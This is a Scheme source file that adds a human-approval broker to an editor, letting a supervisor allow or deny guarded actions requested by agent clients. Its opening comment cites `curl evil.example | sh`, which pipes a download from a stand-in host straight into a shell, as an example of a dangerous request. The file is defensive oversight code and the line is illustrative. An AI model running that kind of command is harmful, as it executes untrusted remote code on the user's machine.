;;; Asking a human before letting a program do something.
;;;
;;; The capability system answers "may this client name this procedure" with a
;;; yes or a no fixed when the profile was written. That is the right shape for
;;; a boundary and the wrong shape for a decision that depends on what is being
;;; asked: `sort` and `curl evil.example | sh` are the same procedure with the
;;; same authority and are not the same request. Every agent client has learned
;;; to close that gap the same way — approve, deny, remember, or turn the asking
;;; off — and there is no reason an editor should be different.
;;;
;;; So this is a broker between the two. A confined client asking for something
;;; guarded gets one of three answers: `allow`, `deny`, or `pending` — and
;;; pending means a human is being asked and the caller should try again. It
;;; does not mean the call is blocked waiting, because it cannot: the request
;;; and the human's answer arrive on the same single-threaded event loop, so a
;;; call that waited would freeze the editor the human needs in order to answer.
;;; Retry-after-approval is the shape that falls out of that honestly.
;;;
;;; WHAT COUNTS AS A PROGRAM. A keystroke is a human's intent; an expression is
;;; a program's. `|` pressed at a keyboard is not brokered, and
;;; `(pipe-selections "...")` evaluated over the socket is — the same client,
;;; the same authority, different actor. An agent that also holds `handle-key`
;;; can of course synthesize the keystroke, so this is a control on
;;; PROGRAMMATIC use and not a sandbox: a profile that must not reach the shell
;;; at all should not be granted `handle-key` either. Saying that plainly is
;;; better than implying a guarantee this cannot make.
;;;
;;; The mode is an ordinary option, so "stop asking me" is one `set-option`:
;;;   ask    — the default; a human decides, and may decide once or for good
;;;   allow  — auto-approve, for a session you are supervising anyway
;;;   deny   — refuse without asking, for a session you are not

(define-option "permission-mode" "ask"
  (lambda (value)
    (and (string? value)
         (if (member value '("ask" "allow" "deny")) #t #f))))

;; Rules come in two grains, because the request does. An exact rule answers one
;; request; a KIND rule answers a whole class of them -- every read, every
;; execute -- and that grain exists because the asker already classified the
;; call. Keying "always" on a free-text detail alone makes it nearly useless
;; against an agent, where every call differs: "always allow `git status
;; --short`" will not cover `git status`. Trusting the classification the asker
;; already did is better than inventing a matcher to recover it.
(define *permission-rules* '())         ; kind\ndetail -> allow | deny
(define *permission-kind-rules* '())    ; kind -> allow | deny
(define *permission-grants* '())        ; (kind detail client), one shot
(define *permission-pending* '())       ; (id kind detail client continuations)
(define *permission-sequence* 0)

(define (permission--key kind detail) (string-append kind "\n" detail))

(define (permission-rules) (reverse *permission-rules*))
(define (permission-requests) (reverse *permission-pending*))

(define (permission-forget-rules)
  (set! *permission-rules* '())
  (set! *permission-kind-rules* '())
  (set! *permission-grants* '())
  #t)

;; The exact rule wins over the kind rule, so "never this one" survives "allow
;; everything of this sort" -- the specific answer is the more recent thought.
(define (permission--rule kind detail)
  (let ((exact (get-entry (permission--key kind detail) *permission-rules*))
        (broad (get-entry kind *permission-kind-rules*)))
    (cond (exact (string->symbol exact))
          (broad (string->symbol broad))
          (else #f))))

(define (permission--remember kind detail decision)
  (set! *permission-rules*
        (put-entry (permission--key kind detail) decision *permission-rules*))
  decision)

(define (permission--remember-kind kind decision)
  (set! *permission-kind-rules*
        (put-entry kind decision *permission-kind-rules*))
  decision)

(define (permission-kind-rules) (reverse *permission-kind-rules*))

;; What the status line counts. An approval waiting behind a dismissed picker
;; is the thing an editor must not lose track of.
(define (permission-pending-count) (length *permission-pending*))

;; A one-shot grant is what "allow once" leaves behind for the retry to consume.
;; It is keyed on the CLIENT as well as the request, so approving something for
;; one agent does not quietly approve it for another.
(define (permission--grant kind detail client)
  (set! *permission-grants*
        (cons (list kind detail client) *permission-grants*))
  #t)

(define (permission--take-grant kind detail client)
  (let ((wanted (list kind detail client)))
    (and (member wanted *permission-grants*)
         (begin (set! *permission-grants*
                      (let drop ((rest *permission-grants*) (out '()) (done #f))
                        (cond ((null? rest) (reverse out))
                              ((and (not done) (equal? (car rest) wanted))
                               (drop (cdr rest) out #t))
                              (else (drop (cdr rest) (cons (car rest) out) done)))))
                #t))))

;; Whoever is asked, which is deliberately NOT the requester: a program cannot
;; approve itself. The oldest connected client is the human who started the
;; session, which is the one worth interrupting.
(define (permission-supervisor requester)
  (let loop ((rest (clients)))
    (cond ((null? rest) #f)
          ((equal? (car rest) requester) (loop (cdr rest)))
          (else (car rest)))))

(define (permission--find id)
  (let loop ((rest *permission-pending*))
    (cond ((null? rest) #f)
          ((= (car (car rest)) id) (car rest))
          (else (loop (cdr rest))))))

(define (permission--drop id)
  (set! *permission-pending*
        (let loop ((rest *permission-pending*) (out '()))
          (cond ((null? rest) (reverse out))
                ((= (car (car rest)) id) (loop (cdr rest) out))
                (else (loop (cdr rest) (cons (car rest) out)))))))

(define (permission--already-pending kind detail client)
  (let loop ((rest *permission-pending*))
    (cond ((null? rest) #f)
          ((and (string=? (cadr (car rest)) kind)
                (string=? (caddr (car rest)) detail)
                (equal? (cadddr (car rest)) client))
           (car rest))
          (else (loop (cdr rest))))))

;; A second asker for the same pending thing joins the queue behind the same
;; question rather than raising a second one; both are answered at once.
(define (permission--attach entry continuation)
  (when continuation
    (set! *permission-pending*
          (map (lambda (item)
                 (if (= (car item) (car entry))
                     (list (car item) (cadr item) (caddr item) (cadddr item)
                           (cons continuation (list-ref item 4)))
                     item))
               *permission-pending*)))
  'pending)

;; The four answers every agent client offers, because they are the four a
;; person actually has: yes, yes and stop asking, no, no and stop asking.
(define (permission--prompt entry)
  (let* ((id (car entry)) (kind (cadr entry)) (detail (caddr entry))
         (client (cadddr entry))
         (supervisor (permission-supervisor client)))
    (and supervisor
         (open-picker-for supervisor
           (list (list (string-append "allow once: " client ": " kind " " detail)
                       (lambda () (permission-answer id "once")))
                 (list "allow always" (lambda () (permission-answer id "always")))
                 (list (string-append "allow every " kind)
                       (lambda () (permission-answer id "kind")))
                 (list "deny" (lambda () (permission-answer id "deny")))
                 (list "deny always" (lambda () (permission-answer id "never")))
                 (list (string-append "deny every " kind)
                       (lambda () (permission-answer id "never-kind"))))))))

(define (permission--enqueue kind detail client continuation)
  (let ((existing (permission--already-pending kind detail client)))
    (if existing
        (permission--attach existing continuation)
        (let ((entry (begin (set! *permission-sequence* (+ *permission-sequence* 1))
                            (list *permission-sequence* kind detail client
                                  (if continuation (list continuation) '())))))
          (set! *permission-pending* (cons entry *permission-pending*))
          (if (not (permission--prompt entry))
              ;; nobody to ask is not the same as nobody objecting
              (begin (permission--drop (car entry))
                     (message-for #f (string-append "no one to approve " kind
                                                    " for " client))
                     (permission--settle (if continuation (list continuation) '())
                                         'deny))
              (begin (message-for #f (string-append client " is asking to " kind
                                                    ": " detail))
                     (notify-all-views)
                     (run-hook "permission-requested" kind detail client)
                     'pending))))))

;; Every waiting caller gets the same answer, and a handler that raises must not
;; stop the others from being told.
(define (permission--settle continuations decision)
  (for-each (lambda (continuation)
              (catch #t
                (lambda () (continuation decision))
                (lambda failure (message "permission continuation error"))))
            continuations)
  decision)

(define-hook "permission-requested"
  "A confined client asked for something guarded. Receives the kind, the detail, and the client.")

;; allow | deny | pending. `pending` means a human is being asked; the caller
;; should report that and be tried again, not spin.
;; An optional CONTINUATION is what lets an asynchronous caller wait properly
;; rather than retry. A socket EVAL cannot: its answer is the reply to a request
;; already in flight on the one event loop the human also needs. An ACP agent
;; can, because its protocol is asynchronous -- so it simply does not get its
;; JSON-RPC reply until a human answers, which is what a person expects and
;; what the retry dance was standing in for.
(define (request-permission kind detail . rest)
  (unless (and (string? kind) (string? detail))
    (error 'wrong-type-arg "a permission request needs a kind and a detail"))
  (let* ((continuation (if (null? rest) #f (car rest)))
         (waiting (if continuation (list continuation) '()))
         (client (or (core-current-client) "batch"))
         (rule (permission--rule kind detail))
         (mode (option "permission-mode")))
    (cond (rule (permission--settle waiting rule))
          ((permission--take-grant kind detail client)
           (permission--settle waiting 'allow))
          ((string=? mode "allow") (permission--settle waiting 'allow))
          ((string=? mode "deny") (permission--settle waiting 'deny))
          (else (permission--enqueue kind detail client continuation)))))

(define (permission-answer id answer)
  (let ((entry (permission--find (if (string? id) (string->number id) id))))
    (if (not entry)
        (begin (message "no such permission request") #f)
        (let ((kind (cadr entry)) (detail (caddr entry)) (client (cadddr entry))
              (waiting (list-ref entry 4)))
          (permission--drop (car entry))
          (cond ((string=? answer "once")
                 (permission--grant kind detail client)
                 (message (string-append "allowed once: " kind " " detail)))
                ((string=? answer "always")
                 (permission--remember kind detail "allow")
                 (message (string-append "allowed always: " kind " " detail)))
                ((string=? answer "kind")
                 (permission--remember-kind kind "allow")
                 (message (string-append "allowed every " kind)))
                ((string=? answer "never")
                 (permission--remember kind detail "deny")
                 (message (string-append "denied always: " kind " " detail)))
                ((string=? answer "never-kind")
                 (permission--remember-kind kind "deny")
                 (message (string-append "denied every " kind)))
                (else (message (string-append "denied: " kind " " detail))))
          (permission--settle waiting
                              (if (member answer '("once" "always" "kind"))
                                  'allow 'deny))
          (notify-all-views)
          (run-hook "permission-answered" kind detail client)
          answer))))

(define-hook "permission-answered"
  "A permission request was answered. Receives the kind, the detail, and the client.")

;; The queue, for a human who dismissed the prompt or was not connected when it
;; arrived. Choosing a request re-opens the same four answers.
(define (permission-review)
  (if (null? *permission-pending*)
      (begin (message "nothing is waiting for approval") #f)
      (open-picker
        (map (lambda (entry)
               (list (string-append (cadddr entry) ": " (cadr entry) " "
                                    (caddr entry))
                     (lambda () (permission--prompt entry))))
             (permission-requests)))))

(define-command "permission-review" (lambda () (permission-review))
  "Answer whatever is waiting for approval.")

;; Answering is deliberately NOT granted to any profile. The supervisor reaches
;; it through the picker and the keymap, both of which run the stored rootlet
;; closure; a client that could NAME it could answer another agent's request.
(map-key "extension-leader" "P" "permission-review")

;; Deciding is a human act, so the guard is on the ACTOR rather than on the
;; profile: a trusted caller is the image itself, and a keystroke is a person.
(define (permission-brokered?)
  (and (= 0 *key-dispatch-depth*)
       (not (string=? (or (core-current-profile) "trusted") "trusted"))))

;; The shape every guarded operation uses: allowed, or raise something the
;; caller can tell apart. Pending is not a failure, it is "ask me again".
(define (require-permission kind detail)
  (if (not (permission-brokered?))
      #t
      (let ((decision (request-permission kind detail)))
        (cond ((eq? decision 'allow) #t)
              ((eq? decision 'deny)
               (error 'permission-denied
                      (string-append kind " denied: " detail)))
              (else
               (error 'permission-pending
                      (string-append kind " awaiting approval, try again: "
                                     detail)))))))
